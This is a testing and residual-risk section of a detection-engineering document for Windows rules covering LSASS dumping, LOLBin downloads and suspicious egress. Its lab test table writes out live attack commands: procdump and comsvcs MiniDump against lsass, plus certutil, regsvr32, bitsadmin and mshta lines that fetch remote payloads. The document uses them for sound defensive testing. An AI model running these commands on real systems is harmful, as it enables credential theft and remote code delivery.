# Testing approach and residual risk

## Testing approach

### Unit tests on synthetic events

Each branch of each rule gets a positive case and a negative case as a recorded event, in
Sysmon field names, checked into `tests/events.json` next to the rule. `tests/run_tests.py`
evaluates the detection block of each rule against the corpus and asserts that the positive
events match and the negative events do not. Twenty two cases ship with this repository and
all of them pass.

The harness implements the field modifiers the rules use (`endswith`, `startswith`,
`contains`, `cidr`, `all`) and the boolean operators with parentheses, so it validates the
rule logic and the branch structure. It does not validate the backend mapping: a field that
the pipeline renames, or a value type that the collector changes, will still pass here and
fail in production. That gap is covered by shadow mode, not by the unit corpus.

Cases per rule:

| Rule | Positive cases | Negative cases |
| --- | --- | --- |
| LSASS | read mask open by a non-security binary, write mask open, `MiniDumpWriteDump` via `dbgcore`, duplicate handle 0x40 | Defender scan, `WerFault` crash dump, `tasklist`, an open with 0x1000 only |
| User app egress | Word to 4444, browser to 9001 over TCP, reader to a public IP on 8081 | Chrome to 443, Teams media over UDP 50000, browser to a proxy on 3128 (documented as expected noise), Word to a printer on 9100 |
| LOLBin | `certutil -urlcache` with a URL, `mshta javascript:` with a URL, `regsvr32 /s /u /i:http`, `powershell -enc` with a blob, `msbuild` with a `DownloadString` argument | `certutil -dump`, `regsvr32` registering a local DLL, `rundll32 printui.dll`, `curl` to an internal API, a logon script from SYSVOL |
| Correlation | three constituent events on one host inside the window | three events on three hosts, two events on one host, three events spread over two hours, three events with a duplicate of one |

### Atomic tests in a lab

Run the technique, not the tool, and check both the alert and the field population:

| Test | Technique | What to confirm |
| --- | --- | --- |
| `procdump -ma lsass.exe out.dmp` | T1003.001 | Fires on the write branch. Mask 0x1FFFFF or 0x1438 depending on the build |
| `rundll32 comsvcs.dll, MiniDump <pid> out.dmp full` | T1003.001 | Fires on the dump module branch via `dbgcore.dll` in the trace |
| Copy a dumper to `svcupdate.exe` and run it | T1003.001 | Fires anyway. This is the test that proves the mask logic works |
| `certutil -urlcache -split -f http://host/a.exe a.exe` | T1105 | Fires on the fetch branch, with the URL in the alert |
| `mshta javascript:...` with a remote scriptlet | T1218.005 | Fires on the fetch branch |
| `regsvr32 /s /u /i:http://host/x.sct scrobj.dll` | T1218.010 | Fires on the fetch branch |
| `bitsadmin /transfer j http://host/a.exe c:\temp\a.exe` | T1105 | Fires on the fetch branch |
| Beacon over 4444 from a browser process | T1071.001 | Fires on the egress rule, medium, then correlates if the other two follow |

Each test records: whether the alert fired, the delay between execution and alert, which
fields were populated, and whether the enrichment stage had everything it needed. A test
that fires but arrives with an empty command line is a failed test, not a pass.

### Validation of the negative space

The tests above prove the rules fire. They do not prove the rules stay quiet. Run a week of
shadow mode against production, with alerting disabled and volume recorded per branch, and
compare the recorded volume against the estimates in each document. A branch that is an order
of magnitude above its estimate is mis-specified, not just noisy.

### Regression and change control

The rule set lives in version control with the test corpus. Every change runs the corpus in
CI. Rule ids are stable across edits, because the correlation rule references them by id and
because suppression lists in the pipeline reference them too. A rule that is retired keeps
its id and is marked deprecated rather than deleted, so old tickets still resolve.

### Purple team cadence

Quarterly, at minimum. The exercise should include at least one technique that the rules are
expected to miss, because the value of the exercise is measuring the gap, not confirming the
detections. Track time to detect per technique and keep the history; the trend matters more
than any single result.

## Residual risk

What this rule set does not cover, in rough order of how much it should worry the reader.

1. **Kernel level credential theft.** A vulnerable signed driver reading lsass memory
   bypasses event 10 entirely. Mitigation is the driver blocklist, HVCI and driver load
   monitoring, not a rule.
2. **Signed binary abuse for dumping.** A native dump through a signed Microsoft binary is
   caught only by the dump module branch and by `.dmp` file writes. If the dump is written to
   a network share or deleted immediately, coverage drops to the file write rule that does not
   exist in this set.
3. **Credential material outside lsass.** Browser credential stores, DPAPI blobs, cloud
   tokens in the user profile, Kerberos tickets in other process memory, and SSH keys are all
   outside the scope of these rules. A full credential access programme needs separate
   coverage for each.
4. **Command and control over 443.** The egress rule is port based and will not see the most
   common case. It depends on proxy, TLS and DNS telemetry to be useful, and that telemetry
   is not part of this repository.
5. **Hosts without Sysmon.** Servers without Sysmon, or with event 10 disabled, are blind to
   the first rule. Coverage is only as good as the deployment.
6. **Log tampering.** An attacker with administrator rights can stop the Sysmon service,
   clear the event log, or modify the configuration. Detection of that activity is a separate
   rule set (service state changes, event 1102, configuration hash monitoring) and is not
   included here.
7. **Encrypted and domain fronted command and control.** Even with proxy logs, a beacon to a
   mainstream CDN over TLS is hard to separate from normal traffic without JA3 or JA4 and
   payload inspection.
8. **Cloud identity attacks.** The rules are endpoint and network rules. An attack that stays
   in the identity provider, or in a cloud control plane, produces no Sysmon events at all.
9. **Insider use of legitimate tools.** An administrator running procdump with a ticket looks
   exactly like an administrator running procdump without one. The rules surface the activity;
   they cannot judge intent.
10. **Non-Windows platforms.** No coverage. macOS and Linux need their own rule set, and the
    data sources are different enough that porting these rules would be a mistake.

## Metrics to keep after go live

- Alerts per day per rule and per branch. Volume is the first sign of drift.
- Precision per rule at thirty days, measured by analyst disposition, not by whether the
  alert was closed.
- Time from event to alert, sampled weekly.
- Percentage of alerts arriving with full enrichment. An alert without context costs an
  analyst ten minutes it should not cost.
- Count of active exclusions and their age. An exclusion list with no expiry is a rule being
  slowly deleted.
